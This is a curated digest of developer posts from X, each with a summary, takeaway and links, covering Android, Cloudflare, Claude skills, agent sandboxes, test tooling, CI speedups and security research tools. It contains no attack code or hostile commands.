- **[Essentials 'Shut-Up!' hides USB debugging only while banking apps are open](https://x.com/Dhananjay_Tech/status/2116069301929337252)**  
  `Dhananjay_Tech` · `2026-10-30` · `69 replies · 140 reposts · 1.4K likes · 1.5K bookmarks · …`
  - **Essence:** Dhananjay shares an Android tip for developers whose banking and UPI apps break when USB debugging is on. The Essentials app (open source, free, made by Sameera, repo sameerasw/essentials) has a 'Shut-Up!' feature that hides Developer Options and USB and wireless debugging only while chosen apps are open, then turns them back on when you close the app. The screenshot shows the app picker with Aadhaar, Axis Mobile, iMobile, OneCard, RailOne, SBI Card and YONO SBI enabled. In the thread: install it, search 'Shut up', select the app and add a shortcut to the home screen, then launch the app from that shortcut. Replies list alternatives: Geto (T31n/Geto, also on F-Droid), SU_IMD, and IMD from …
  - **Takeaway:** A free fix for banking apps that block USB debugging. Test each app, since some detect Shizuku.
  - **Try it:** [github.com/sameerasw/essentials](https://github.com/sameerasw/essentials) · [github.com/T31n/Geto](https://github.com/T31n/Geto)
  - 🏷 android, usb-debugging, upi, banking-apps, shizuku
- **[Make projects run in dev with no setup; use one secrets-manager key everywhere else](https://x.com/davis7/status/2115196138894893196)**  
  `Ben Davis` · `2026-10-27` · `49 replies · 22 reposts · 1.1K likes · 688 bookmarks · …`
  - **Essence:** Ben Davis recommends designing projects so they run in development without setup or env vars. When you need real environment values, use a secrets manager so you only need one key. He names Infisical as the best he has found. Replies add alternatives: varlock.dev (AI-safe .env files), dotenvx (commit encrypted env files so teams sync without a cloud), Convex, and Vercel Environments. The Infisical team replies and asks for feedback.
  - **Takeaway:** A simple rule for new repos: zero-config dev, one key for secrets. Compare Infisical, varlock and dotenvx.
  - **Try it:** [varlock.dev](https://varlock.dev/) · [dotenvx.com](https://dotenvx.com/)
  - 🏷 env-vars, secrets, infisical, developer-experience
- **[Replace Next.js + Vercel + Supabase with one Cloudflare Worker for about $5 a month](https://x.com/ibothinks/status/2113955968010563974)** ⭐  
  `ibo` · `2026-10-24` · `153 replies · 177 reposts · 2.4K likes · 2.6K bookmarks · …`
  - **Essence:** ibo says you no longer need Next.js, Vercel and Supabase. The mapping: Next.js to TanStack Start or vinext, Vercel to Workers, Supabase Postgres to D1, Supabase Auth to Better Auth on D1, Supabase Storage to R2, realtime to Durable Objects, Redis to KV, and background jobs to Queues plus Cron Triggers. One worker, one bill, about 5 dollars a month. In the thread he says a product of his runs on this stack, tells you to have the AI avoid N+1 queries, and says anyone who hits the 10 GB limit is making enough money to migrate (with a link to a write-up on outgrowing D1). Replies push back: Theo says D1 makes the post hard to take seriously, others say each D1 database is capped at 10 GB, one …
  - **Takeaway:** A useful map from the usual stack to Cloudflare primitives. Check D1's 10 GB cap and spend alerts before you commit.
  - 🏷 cloudflare, workers, d1, r2, durable-objects
- **[UX references your agent should read: Laws of UX, Nielsen, GOV.UK, Inclusive Components, Apple HIG](https://x.com/nurijanian/status/2113600826874950119)**  
  `George from 🕹prodmgmt.world` · `2026-10-23` · `13 replies · 15 reposts · 370 likes · 651 bookmarks · 20.9K …`
  - **Essence:** George lists five sources to give a design agent: Laws of UX, Nielsen's 10 usability heuristics, the GOV.UK Design System, Inclusive Components by Heydon Pickering and Apple's Human Interface Guidelines. After the prototype builds, ask the system which usability heuristic each screen breaks, then make it highlight the exact element on the screen that causes each problem. A self-reply promotes his PM harness for Claude Code and Codex. Replies add the WAI-ARIA Authoring Practices for keyboard behaviour, a GOV.UK check (after an invalid form submit, focus the error summary and link each error to its field, tested by keyboard), and the point that heuristics do not stop an agent putting three …
  - **Takeaway:** A short reading list plus a two-step critique loop you can paste into a design prompt.
  - **Try it:** [lawsofux.com](https://lawsofux.com/) · [design-system.service.gov.uk](https://design-system.service.gov.uk/) · [inclusive-components.design](https://inclusive-components.design/)
  - 🏷 ux, heuristics, design-systems, accessibility, agents
- **[ffmpeg-skill: Claude edits finished videos from a folder with one prompt](https://x.com/guilhermebrasil/status/2113751145160061438)**  
  `guilherme` · `2026-10-23` · `44 replies · 188 reposts · 2.9K likes · 5K bookmarks · …`
  - **Essence:** Guilherme answers his own question about a video editing skill for Claude with ffmpeg-skill (kajisho5/ffmpeg-skill). Claude watches the video and edits it in high quality and fast, and he calls it the best he found for editing ready footage. In the thread he put several interview videos in a folder with the skill, described the result, and Claude joined them, added image effects, captions with correct timing and transitions. All edits are done by prompt. For simple edits with cuts, effects and captions it is enough; for motion graphics use Remotion, Brag or Hyperframe. Replies share alternatives such as SaneVideo, video-bitedit and heditor, and ask whether fine-tuning is possible or whether …
  - **Takeaway:** A practical skill for cuts, captions and transitions. For animated graphics, pair it with Remotion.
  - **Try it:** [github.com/kajisho5/ffmpeg-skill](https://github.com/kajisho5/ffmpeg-skill)
  - 🏷 ffmpeg, video-editing, claude-skills, remotion
- **[Internet Archive's free API gives Claude 17M films and 14M recordings for edits](https://x.com/ElliotPadfield/status/2113393903923581149)** 🎬  
  `Elliot Padfield` · `2026-10-22` · `70 replies · 241 reposts · 3.6K likes · 8.3K bookmarks · …`
  - **Essence:** Elliot says that if you edit video with Claude you can give it archive.org's free API (no key) and ask it to search the Prelinger and 78rpm collections for archival b-roll or period music. The collections include 10,000+ Prelinger films (public-domain stock footage), 187,000 78rpm records and 300,000+ live concert recordings. He suggests the clips suit artsy ads for tech. In replies, someone built an MCP for it (edigeh/broll-mcp), one user asks him to delete the post to avoid a tragedy of the commons, and others ask people to support the Internet Archive. A copyright caveat: footage can be public domain while a music recording can still get a Content ID claim.
  - **Takeaway:** A free source of b-roll and old music for agent edits. Check each item's rights, and support the Archive.
  - **Try it:** [archive.org/developers](https://archive.org/developers/) · [github.com/edigeh/broll-mcp](https://github.com/edigeh/broll-mcp)
  - 🏷 internet-archive, b-roll, video-editing, public-domain, api
- **[Cloudflare security-audit skill finds bugs even with cheap models](https://x.com/jurbed/status/2112973191157252103)** ⭐  
  `Juraj Bednar🏴💛🌘` · `2026-10-21` · `133 replies · 802 reposts · 8.7K likes · 16.2K bookmarks · …`
  - **Essence:** Juraj recommends Cloudflare's security-audit skill (cloudflare/security-audit-skill): run it on all your software, even after a model has audited it, and it works in any agent harness. He says it works with Opus 5.5, then corrects himself that it does not work with GPT models. With free Minimax M3.1 it found critical bugs that Opus, Fable and Astra missed. He ends a run by writing 'fix all, commit, push, deploy', and tells you to have the agent reproduce each finding to verify it. Replies warn about the cost and limits: it eats a lot of tokens, frontier models can stop halfway when they find a real vulnerability, and one user asks how false positives are handled across repos. A related …
  - **Takeaway:** Run it on your own repos with a cheap model, and verify each finding. The Vercel free window ended on 10 Nov 2026.
  - **Try it:** [github.com/cloudflare/security-audit-skill](https://github.com/cloudflare/security-audit-skill)
  - 🏷 security, audit, claude-skills, cloudflare, vercel
- **[Gr8r Studio task manager: demo and repo, but replies say the license is missing](https://x.com/zahragr8r/status/2113188860121501711)** 🎬  
  `Zahra` · `2026-10-22` · `20 replies · 39 reposts · 701 likes · 1.1K bookmarks · …`
  - **Essence:** Zahra shares an open-source task manager with a demo (gr8r-taskmanagement on Vercel) and the GitHub repo gr8rstudio/gr8r-studio, saying it already has 1,000+ stars and that Claude makes her team very fast. Three replies point out it is not fully open source without a license. Other replies in the thread are more useful than the post: Guillermo Rauch says Vercel Security Reviews found 6,817 vulnerabilities in 24 hours and were free until 10 Nov (that offer has ended), and Matt Pocock's prompt of the day is 'How do we make this change fully verifiable?', which makes the agent verify its changes by signing up to real services and clicking through the frontend. Cloudflare's security-audit skill …
  - **Takeaway:** The project itself is minor. Keep the 'fully verifiable' prompt. The Vercel free-review window ended on 10 Nov 2026.
  - **Try it:** [github.com/gr8rstudio/gr8r-studio](https://github.com/gr8rstudio/gr8r-studio/) · [gr8r-taskmanagement.vercel.app](https://gr8r-taskmanagement.vercel.app/)
  - 🏷 open-source, task-manager, licensing, verification-prompt
- **[Details MCP: 'give claude better taste' for UI work](https://x.com/details_so/status/2112972928161808414)**  
  `Details` · `2026-10-21` · `19 replies · 53 reposts · 1.7K likes · 3.4K bookmarks · …`
  - **Essence:** Details posts one line, 'give claude better taste', with the link details.so/mcp. It is a design MCP for coding agents; the post has no more detail. In the thread the team asks a user which OS and browser they use after a bug report. Replies say impeccable.style does a similar job without a price tag, ask how the MCP passes motion references such as timing and easing that a screenshot cannot capture, and suggest that you can also save a page and hand it to Claude. Unrelated promoted replies fill the rest of the thread.
  - **Takeaway:** Compare with impeccable and TasteSkill before you pay for another design layer.
  - **Try it:** [details.so/mcp](https://details.so/mcp)
  - 🏷 mcp, design-taste, frontend, claude
- **[TasteSkill v2.1 adds dashboards, real app parts in landing pages and a frame check](https://x.com/LexnLin/status/2112674349132194185)** 🎬  
  `Leon Lin` · `2026-10-20` · `48 replies · 67 reposts · 1.5K likes · 1.6K bookmarks · …`
  - **Essence:** Leon releases TasteSkill v2.1, installed with npx skills add Leonxlnx/taste-skill. It now supports dashboards and app screens. Landing pages for software show real, working parts of the app and not fake mockups. A new frame check looks for a missing title on the first screen, uneven margins, random alignment and empty gaps. There are also new motion recipes and more layouts, and one skill now covers everything including redesigns, with the old styles moved to taste-skill-classics and the image skills to imagegen-skills. The launch video was made with Opus 5.5. He says v2.2 is in work and that full app design is not supported yet. Replies praise the fast shipping (v2 was one week earlier). …
  - **Takeaway:** A quick follow-up release. Update if you already use TasteSkill, and test the new frame check on a dashboard.
  - **Try it:** [github.com/Leonxlnx/taste-skill](https://github.com/Leonxlnx/taste-skill)
  - 🏷 taste-skill, ui, dashboards, claude-skills
- **[Revyl: free cloud workspace for mobile developers with iOS and Android simulators](https://x.com/hxyden/status/2112251663218286944)** 🎬  
  `hayden` · `2026-10-19` · `7 replies · 12 reposts · 147 likes · 161 bookmarks · 14.1K …`
  - **Essence:** Hayden announces a free cloud workspace for every mobile developer from Revyl: cloud builds, iOS and Android simulators, app maps and proof on every PR. In the thread you can start free at revyl.com, and if you need a thousand devices you can get them, but not for free. Replies note the free tier is only 20 concurrent devices and ask whether it is a dual-platform simulator service and whether remote control of simulators works for local development. Revyl later adds web support, with a full replay, every step, logs, network and performance on one timeline, and the company confirms in replies that web is live.
  - **Takeaway:** A free trial for cloud simulators and PR proof. Check the 20-device limit and whether it fits your build flow.
  - **Try it:** [revyl.com](https://revyl.com/)
  - 🏷 mobile-dev, simulators, cloud-devices, ci
- **[everystate: a Rust TLA+ model checker so agents can find race conditions without Java](https://x.com/mattzcarey/status/2122815603841040517)**  
  `Matt Carey` · `2026-11-17` · `24 replies · 24 reposts · 370 likes · 442 bookmarks · 15K …`
  - **Essence:** Matt Carey releases everystate, an experimental TLA+ model checker written in Rust for coding agents. It aims for full TLC compatibility and needs no Java, which earlier TLA+ tools required. He says it proves that an agent did what you expected, and you can use it from the CLI or from code. He builds the states from code and English descriptions. Follow-up posts say it is quicker than the Java engine on all his examples, with a faster 0.4.0 to come. A second bookmarked post gives the prompt to use: tell your agent to use the repo's formal verification skill to find race conditions. Replies point to Feynman (feynman.leostera.dev), which implements most of TLA and an integer core checker. …
  - **Takeaway:** Try it on code with sync or concurrency logic. The tool is experimental, so treat a pass as a strong hint and not as proof.
  - **Try it:** [github.com/mattzcarey/everystate](https://github.com/mattzcarey/everystate) · [feynman.leostera.dev](https://feynman.leostera.dev/) · [x.com/mattzcarey/status/2122821279107428487](https://x.com/mattzcarey/status/2122821279107428487)
  - 🏷 tla-plus, formal-verification, rust, model-checking, agents
- **[Landmines: Oxlint rules that ban lazy AI-written tests and slop structure](https://x.com/lukeshiels/status/2122782710414336458)** 🎬 ⭐  
  `Luke Shiels` · `2026-11-17` · `13 replies · 38 reposts · 947 likes · 1.7K bookmarks · 56K …`
  - **Essence:** Luke Shiels open-sources Landmines, a set of Oxlint plugins from Interfere. He says AI mostly writes useless tests and no skill file stops it from taking the lazy path to a green CI. The test rules ban mocks and artificial delays and require MSW for network interception, so you use the real Stripe SDK and not a fake copy. The structure rules require tests next to the code, a semantic suffix for test files, and no global export conditions, which he says speeds up tests a lot. His team went from about 100 PRs a week to over 1,200 a week after the rollout. This number is his own claim. More ban categories are in testing. In a reply he says custom rules work because Oxlint supports that …
  - **Takeaway:** A practical way to enforce test quality with lint rules instead of prose. Treat the 12x PR growth as the author's claim.
  - **Try it:** [github.com/interfere-inc/landmines](https://github.com/interfere-inc/landmines)
  - 🏷 oxlint, linting, ai-tests, msw, agents
- **[eve 1.0 is generally available: open-source framework for production agents](https://x.com/eve/status/2122757457101681075)** 🎬  
  `eve` · `2026-11-17` · `15 replies · 104 reposts · 676 likes · 510 bookmarks · …`
  - **Essence:** The eve account announces eve 1.0, now generally available. You build agents on your own harness, ship multi-tenant and multiplayer agents, govern and trace sessions with Agent Runs, and render agent UIs with Next.js, Nuxt and other frameworks. The linked Vercel blog post says eve is open source, saves progress through the Workflow SDK so an agent resumes after a crash, and has native channels such as Slack, Teams, Discord and GitHub. Managed hosting runs on Vercel Workflows and Vercel Sandbox. Replies are mostly congratulations. One asks whether Agent Runs tracing costs extra, and the captured replies give no answer.
  - **Takeaway:** Read the blog post before you pick eve over your own agent loop. Check the price of Agent Runs tracing first.
  - **Try it:** [vercel.com/blog/eve-is-now-generally-available](https://vercel.com/blog/eve-is-now-generally-available)
  - 🏷 eve, vercel, agents, framework, multiplayer
- **[Daytona adds macOS sandboxes for agents (M4, M4 Pro, M5 Pro)](https://x.com/ivanburazin/status/2122721729512628713)** 🎬 ⭐  
  `Ivan Burazin` · `2026-11-17` · `110 replies · 110 reposts · 725 likes · 596 bookmarks · …`
  - **Essence:** Ivan Burazin announces that macOS Sandboxes are live on Daytona, on M4, M4 Pro and M5 Pro hardware, with the tagline that agents can finally use a Mac. His thread admits that bare metal is the cheapest way to get a Mac, but says you then do the setup, isolation, imaging and scaling yourself. He says Daytona does not compete on price. You get the whole Mac, and more is coming. Replies point to a bare-metal host that charges about 10 euros a day (macduty.com). One asks whether agents can run the iOS Simulator in these sandboxes, and the captured replies give no answer. Another asks whether these are VMs or full Macs.
  - **Takeaway:** Useful when an agent needs Xcode, the iOS Simulator or macOS UI. Compare the price with a bare-metal host first.
  - **Try it:** [app.daytona.com](https://app.daytona.com/) · [macduty.com](https://macduty.com/)
  - 🏷 daytona, macos, sandbox, agents, ios-simulator
- **[AGENTS.md rule: agents must start dev servers from their own shell so they end with the session](https://x.com/davekiss/status/2122345604252618919)**  
  `Dave Kiss` · `2026-11-16` · `4 replies · 41 likes · 44 bookmarks · 3.7K views`
  - **Essence:** Dave Kiss points out that agents start dev servers and leave them running for days until the laptop fans spin up. Theo's T3 Code AGENTS.md says its servers ran for weeks and filled RAM and swap. So the file tells agents to run dev servers from their own shell, so the servers end with the session. The rule bans nohup, setsid and tmux unless you ask for a server that outlives the session. Replies say a microVM sandbox that reclaims itself removes the problem. Another says an agent left utilities running after it moved out.
  - **Takeaway:** Copy the rule into your AGENTS.md or CLAUDE.md. It costs nothing and stops stray processes.
  - 🏷 agents-md, dev-servers, claude-code, processes, rules
- **[twig: native copy-on-write git worktrees that save disk space for agents](https://x.com/leostera/status/2122320765530124479)** ⭐  
  `Leo 🏴‍☠️` · `2026-11-16` · `50 replies · 28 reposts · 655 likes · 832 bookmarks · 55.4K …`
  - **Essence:** Leo Stera releases twig (git-twig), which makes git worktrees for agents with native copy-on-write and verified materialization. His 512 GB disk can finally breathe. He says large repos use about 80% less space on Ubuntu 26, with bigger gains on macOS, and some builds reach 40 GB a day from a clean target folder. Replies raise limits. Worktrees still share Docker containers and databases, Rust builds still take 6 to 12 GB, and one user worries about pnpm junctions on Windows. A detailed reply says the tool falls back to a slow copy when a repo has a text attribute such as * text=auto. Adding * -text to .git/info/attributes fixes it. Leo asks users to have their agent open a GitHub issue.
  - **Takeaway:** Try it if you run many agent worktrees on a small disk. Check the text attribute issue first.
  - **Try it:** [twig.leostera.dev](https://twig.leostera.dev/) · [github.com/leostera/git-twig](https://github.com/leostera/git-twig)
  - 🏷 git, worktrees, copy-on-write, agents, disk-space
- **[vidscribe: local transcripts and frame sheets so agents can watch videos](https://x.com/samuelxzhang/status/2122058913692746224)** 🎬  
  `Samuel Zhang` · `2026-11-15` · `36 replies · 68 reposts · 1.3K likes · 1.5K bookmarks · …`
  - **Essence:** Samuel Zhang releases /vidscribe, which lets agents watch videos. It uses ffmpeg and adds a local transcript, 16 frames per image and an index that ties each frame to what was said, so the agent knows where to look. He says it saves tokens and keeps accuracy in his eval. It runs on Apple Silicon only, is local and free, and works with any agent. He says Gemini hears music and sounds and vidscribe does not, and he has not run a head-to-head test. Replies ask why it is better than what agents do natively with ffmpeg and why it is Apple-only. His answer is that he uses a Mac. His thread also links OpenFilm. See X-380.
  - **Takeaway:** Useful when an agent must reason over a screen recording or tutorial video. It has no audio understanding beyond speech.
  - **Try it:** [github.com/SamuelZ12/vidscribe](https://github.com/SamuelZ12/vidscribe) · [github.com/openfilm](https://github.com/openfilm/)
  - 🏷 vidscribe, video, ffmpeg, agents, apple-silicon
- **[Amicro: 160+ copy-paste React micro-interaction components](https://x.com/SubhanHQ/status/2121940837064208841)**  
  `Kiyotaka` · `2026-11-15` · `17 replies · 50 reposts · 812 likes · 2.2K bookmarks · 172K …`
  - **Essence:** Kiyotaka posts amicro.dev with the line that vibecoders will thank him later. The site offers 160+ copy-paste React components for motion, transitions and UI effects: buttons, morphing icons, card spreads, 3D carousels, loaders, mono charts and text animations. It also has a CLI and skills. Kiyotaka says it is fully open source. The site says it is backed by the Vercel OSS Program and shows 2,843 stars. Replies ask what it is for, and the post does not explain.
  - **Takeaway:** A good source of ready-made motion for a vibe-coded UI. Check the licence and bundle size before you ship it.
  - **Try it:** [amicro.dev](https://amicro.dev/)
  - 🏷 react, micro-interactions, animation, components, open-source
- **[pdfcn and snapcn: shadcn-style PDF and Remotion video components from an unofficial account](https://x.com/shadcnlabs/status/2121850779862720617)**  
  `Shadcn Labs` · `2026-11-15` · `21 replies · 39 reposts · 1.3K likes · 2.3K bookmarks · …`
  - **Essence:** The Shadcn Labs account posts two projects. pdfcn.dev is a set of PDF components built on Takumi and Forme that works with shadcn/ui and can render on the server. snapcn.dev is a shadcn registry of Remotion components for React video: text animations, captions, device mockups and full scenes, installed with the CLI under an MIT licence. The account says Claude can make launch videos with it. The pdfcn replies are harsh. Many call the output generic AI slop, and one reader says Word or PowerPoint templates look better for financial reports. Several say the name misleads, because the account is not affiliated with shadcn. The account answers that its bio says so. One reader asks for mobile …
  - **Takeaway:** snapcn is the more useful of the two for video work. Neither project is an official shadcn project.
  - **Try it:** [snapcn.dev](https://snapcn.dev/) · [www.pdfcn.dev](https://www.pdfcn.dev/) · [x.com/shadcnlabs/status/2122334078242636163](https://x.com/shadcnlabs/status/2122334078242636163)
  - 🏷 shadcn, remotion, pdf, react, components
- **[Claude Code Code Mode: Claude writes JavaScript to run many tool calls in one step](https://x.com/dani_avila7/status/2121789088499933223)** ⭐  
  `Daniel San` · `2026-11-15` · `167 replies · 102 reposts · 2K likes · 1.9K bookmarks · …`
  - **Essence:** Daniel San reports that Code Mode is available as an experiment in Claude Code 2.1.325. Claude writes JavaScript that runs several tool calls in one step. It can run commands in parallel, chain steps and filter results before it returns them to the model. Enable it with CLAUDE_CODE_EXPERIMENTAL_CODE_MODE=1 or with npx claude-code-templates@latest --setting environment/code-mode, then restart. In his demo with Fable 5.2, Claude ran 13 tool calls in 2 model turns and found all 3 broken Markdown links. Ctrl+O shows the generated code, and permissions and hooks still apply. A reply quotes the docs pitfalls: it works only in the interactive terminal, not with -p, the Agent SDK, the VS Code panel …
  - **Takeaway:** Try it on multi-step tasks and press Ctrl+O to inspect the code. It is interactive-terminal only, so it does not fit scripted runs.
  - **Try it:** [code.claude.com/docs/en/code-mode](https://code.claude.com/docs/en/code-mode)
  - 🏷 claude-code, code-mode, tool-calls, experimental, javascript
- **[Four ways agents cut CI to under 2 minutes: diff-aware tests, shards, parallel jobs, all cores](https://x.com/pontusab/status/2121982070193058191)** ⭐  
  `Pontus Abrahamsson` · `2026-11-14` · `111 replies · 169 reposts · 4.4K likes · 7.9K bookmarks · …`
  - **Essence:** Pontus Abrahamsson says his frontend CI is under 2 minutes. He moved tsc to bun check, turned on every Oxlint rule, filled shards by recorded test time, ran only the tests the diff can reach, and ran lint, typecheck, build and tests in parallel. In replies, Vitest --changed against the merge base runs a test only if it imports a changed file. Lockfile, config or generated-client changes force a full run, and the merge queue and main always run everything. A runtime map was the biggest win. Three related bookmarks add prompts. One is his follow-up post about the instructions he used. Daniel Lockyer's prompt tells the agent to check the runner CPU core count and use every core (public …
  - **Takeaway:** Copy the CI prompt and the diff-aware test idea. Check peak memory and total CI cost before you give every core a worker.
  - **Try it:** [github.com/oxc-project/tsrs](https://github.com/oxc-project/tsrs) · [oxc.rs/blog/2026-11-17-faster-type-aware-linting-wit …](https://oxc.rs/blog/2026-11-17-faster-type-aware-linting-with-tsrs) · [github.com/dblock/already-tested](https://github.com/dblock/already-tested) · [x.com/pontusab/status/2121990184816484483](https://x.com/pontusab/status/2121990184816484483)
  - 🏷 ci, github-actions, vitest, oxlint, sharding, prompts
- **[HexBrain: every disclosed HackerOne report and 405K CVEs on one interactive map](https://x.com/hackerspider1/status/2121200814387798381)** 🎬  
  `Shubham Gupta 🇮🇳` · `2026-11-13` · `76 replies · 194 reposts · 1K likes · 1.1K bookmarks · …`
  - **Essence:** Shubham Gupta builds HexBrain, an interactive map of 15,000+ publicly disclosed HackerOne reports grouped by vulnerability class, weakness and program, with full write-ups on how each bug was found. It also lists 405,000+ CVEs with exploited ones in red, plus bypass and payload libraries. The site says you can connect Claude, ChatGPT or another AI assistant to search it. In the thread he says access is by invitation (DM an email), the map shows what each program accepted, and an MCP exists but free public access costs too much. Replies ask for report status (valid, N/A, informative), a trend over the years, and a comparison of prerequisites between similar findings.
  - **Takeaway:** A strong research aid for authorised bug bounty work. Access is by invitation for now.
  - **Try it:** [hexbrainai.com](https://hexbrainai.com/)
  - 🏷 bug-bounty, hackerone, cve, security, research
- **[offense.sh: disposable sandboxes for security agents, first sandbox free](https://x.com/imranye/status/2121090161073369147)** 🎬  
  `imran` · `2026-11-13` · `5 replies · 5 reposts · 87 likes · 48 bookmarks · 4.9K views`
  - **Essence:** Imran offers a first sandbox free on offense.sh. The site says it brings security agents and tools into disposable sandboxes where you test apps, review findings and evidence, and retest fixes. He asks users to break it and send feedback, and jokes that Claude made it. Replies are weak. One says the sign-up flow is broken, and others say the page looks like a generic AI template. The rest of the captured replies are unrelated feed posts.
  - **Takeaway:** Early and unproven. Try the free sandbox on a test app only.
  - **Try it:** [offense.sh](https://offense.sh/)
  - 🏷 offense-sh, security, sandbox, agents, pentest
- **[OpenCode Font: a typeface cut from the OpenCode wordmark](https://x.com/thdxr/status/2121047123290362335)**  
  `dax` · `2026-11-13` · `60 replies · 47 reposts · 1.9K likes · 506 bookmarks · …`
  - **Essence:** Dax posts the OpenCode Font page (opencode.ai/font) with the line that this is what happens when a designer has AI psychosis. The page shows a typeface cut from the OpenCode wordmark. Replies ask whether the font is open source and what it all means. One joke reply points to llama.ttf, a font with a small LLM inside (fuglede.github.io/llama.ttf). Another complains that the page upsells free utilities.
  - **Takeaway:** A brand curiosity. Check the font licence before you use it.
  - **Try it:** [opencode.ai/font](https://opencode.ai/font) · [fuglede.github.io/llama.ttf](https://fuglede.github.io/llama.ttf/)
  - 🏷 opencode, font, branding, design, typeface
- **[Vercel UI SDK: a library of behaviors for agents that build user interfaces](https://x.com/vercel/status/2120950020249895314)** 🎬  
  `Vercel` · `2026-11-12` · `217 replies · 676 reposts · 6.6K likes · 5.4K bookmarks · …`
  - **Essence:** Vercel introduces the UI SDK with a launch video and a link to vercel-labs/ui, described as a library of behaviors for agents to build the next generation of user interfaces. The post has no body text. Replies ask the useful questions. Will it exist next to Base UI, React Aria and Radix as a new primitive option? How does it differ from pointing an agent at shadcn? Another asks what behaviors means. The captured replies give no answer. The post reached 882.7K views and 5.4K bookmarks.
  - **Takeaway:** Read the repo README, because the post does not explain the idea. Compare it with shadcn before you adopt it.
  - **Try it:** [github.com/vercel-labs/ui](https://github.com/vercel-labs/ui)
  - 🏷 vercel, ui-sdk, agents, frontend, behaviors
- **[Scarlet: Matthew Berman open-sources his AI video editor for macOS and Windows](https://x.com/MatthewBerman/status/2121297629711909166)**  
  `Matthew Berman` · `2026-11-12` · `45 replies · 38 reposts · 605 likes · 706 bookmarks · 39.2K …`
  - **Essence:** Matthew Berman open-sources Scarlet (Forward-Future/scarlet), an AI video editor for macOS and Windows. He says it is buggy but speeds up his editing, and he asks for feedback. The quoted post from 12 Nov asked for testers. In replies he says a demo video will come in 1 to 2 weeks. Readers promise feedback and pull requests, and one says he is building his own editor.
  - **Takeaway:** A real tool that one creator uses daily. Expect bugs and check the repo for builds.
  - **Try it:** [github.com/Forward-Future/scarlet](https://github.com/Forward-Future/scarlet)
  - 🏷 scarlet, video-editing, open-source, macos, windows
- **[/prune-tests skill removes tests that change with the code or can never fail](https://x.com/mazeincoding/status/2122718134679298058)** 🎬 ⭐  
  `Maze` · `2026-11-10` · `55 replies · 94 reposts · 2.9K likes · 4.3K bookmarks · …`
  - **Essence:** Maze releases /prune-tests, a skill that finds and removes tests that change whenever the code changes, check that deleted features are gone, or can never fail. The demo video was made with Opus 5.5. The quoted post, by Samuel Robertson, describes the problem: an agent removes a feature and adds 4,000 lines of tests that assert the feature is gone. Maze says the skill works well in agent reviews and can run on a whole codebase if you have tokens to spend. The skill is in caldoai/skills. One reply says the post text could replace the skill, and Maze says the skill covers more. One user found 19 useless tests on the first run. One reader warns that tests which change with the code often catch …
  - **Takeaway:** Run it as a review pass and read every deletion. Mutation testing is the safer check for tests that look useless.
  - **Try it:** [github.com/caldoai/skills/blob/main/skills/prune-tes …](https://github.com/caldoai/skills/blob/main/skills/prune-tests/SKILL.md)
  - 🏷 skills, tests, ai-slop, claude-code, mutation-testing
- **[Browser Use 1.0.0: the library drops 90% of its code and runs a Python REPL on raw CDP](https://x.com/browser_use/status/2119983662162952278)** ⭐  
  `Browser Use` · `2026-11-10` · `50 replies · 105 reposts · 1.2K likes · 1.2K bookmarks · …`
  - **Essence:** Browser Use releases 1.0.0 with the line that CDP is all you need. The team deleted about 90% of the old library, because a fixed state and action space makes agents worse. Now the agent writes a Python REPL on raw CDP. The post claims the same models do up to 50% better, 2 to 5x cheaper and 2 to 3x faster, and calls it a state-of-the-art web agent. The team will ship fast and asks users to pin the version with ==. A thread reply says the team is 5 people. Replies ask how it relates to browse harness, how it gates high-impact actions such as purchases, whether it is just code mode, and one says the team tried this a year and a half ago. Version 1.0.12 was out by 8 Dec 2026.
  - **Takeaway:** This is a breaking rewrite. Pin the exact version before you upgrade, and check how your agent gates purchases.
  - **Try it:** [github.com/browser-use/browser-use/releases/tag/1.0. …](https://github.com/browser-use/browser-use/releases/tag/1.0.0)
  - 🏷 browser-use, cdp, web-agents, python, release
- **[shadcn's /improve skill: use the best model to audit and write plans for cheaper models](https://x.com/shadcn/status/2119879610724720702)** 🎬 ⭐  
  `shadcn` · `2026-11-09` · `71 replies · 96 reposts · 2.9K likes · 3.1K bookmarks · …`
  - **Essence:** Shadcn says to run /improve with Fable 5.2, because it found results that Opus 5.5 missed. The repo (shadcn/improve) describes the idea: use your most capable model to audit your codebase and write plans that cheaper models execute. The post quotes the 10 Nov launch of Claude Fable 5.2 and Mythos 5.2. Replies say Opus missed an issue and /improve caught it, and several readers installed it. One joke says token use needs improving too. See X-224 and X-297.
  - **Takeaway:** A cheap way to use a strong model once and weaker models many times. Run it on one repo and compare the plans with your own review.
  - **Try it:** [github.com/shadcn/improve](https://github.com/shadcn/improve)
  - 🏷 improve, skills, fable-5-2, planning, audit
- **[An old Android phone as a 24/7 home server: Nextcloud, Pi-hole and Navidrome at 2 to 3 W](https://x.com/0x0SojalSec/status/2119100186874306652)**  
  `Md Ismail Šojal 🕷️` · `2026-11-07` · `57 replies · 176 reposts · 2.7K likes · 2.5K bookmarks · …`
  - **Essence:** Md Ismail Sojal turned a cheap old Android phone into a home server that runs Nextcloud, Pi-hole, Navidrome music streaming and a live status dashboard. It draws 2 to 3 W on battery with the screen off, using a Debian 13 chroot and Magisk, with no extra hardware. His thread links a Reddit homelab post about a similar Xiaomi Redmi 10C build. Replies raise battery risk. One says to cap charge at 80%, and another had a swollen battery after 2 weeks plugged in. One reply says to drop Android for mainline Linux with postmarketOS or Alpine and links a Kubernetes cluster write-up. Others ask about external storage and the dashboard app.
  - **Takeaway:** A fun low-power project. Limit the battery charge or remove the battery before you run it 24/7.
  - **Try it:** [blog.denv.it/posts/pmos-k3s-cluster](https://blog.denv.it/posts/pmos-k3s-cluster/)
  - 🏷 homelab, android, nextcloud, pi-hole, magisk
- **[/refactor-tests: a skill that rewrites AI-made tests to a written standard](https://x.com/zkMarek/status/2125520741709795671)** 🎬 ⭐  
  `zkMarek` · `2026-11-25` · `11 replies · 17 reposts · 451 likes · 752 bookmarks · 31.8K …`
  - **Essence:** zkMarek shares /refactor-tests, a skill in his skills repo. He says AI-written tests got so bad that some people say to delete them, and friends report suites that run for an hour. On one of his projects, three runs of the skill made the tests 10x faster. A big repo can take hours, so he suggests running it on every PR. He says the first run gave the biggest change. The skill uses test templates to avoid weak tests. When it finds a bug, it writes an ignored test and asks if you want to fix it. He made the demo video with Claude from one prompt. The same prompt is also on prompts.one-time-use.com.
  - **Takeaway:** Same problem as the AGENTS.md testing rules: tests that restate the code. Expect slow runs on big repos.
  - **Try it:** [github.com/marekkirejczyk/skills](https://github.com/marekkirejczyk/skills) · [prompts.one-time-use.com/prompts/existing/quality/re …](https://prompts.one-time-use.com/prompts/existing/quality/refactor-tests)
  - 🏷 testing, skills, refactoring, ai-tests
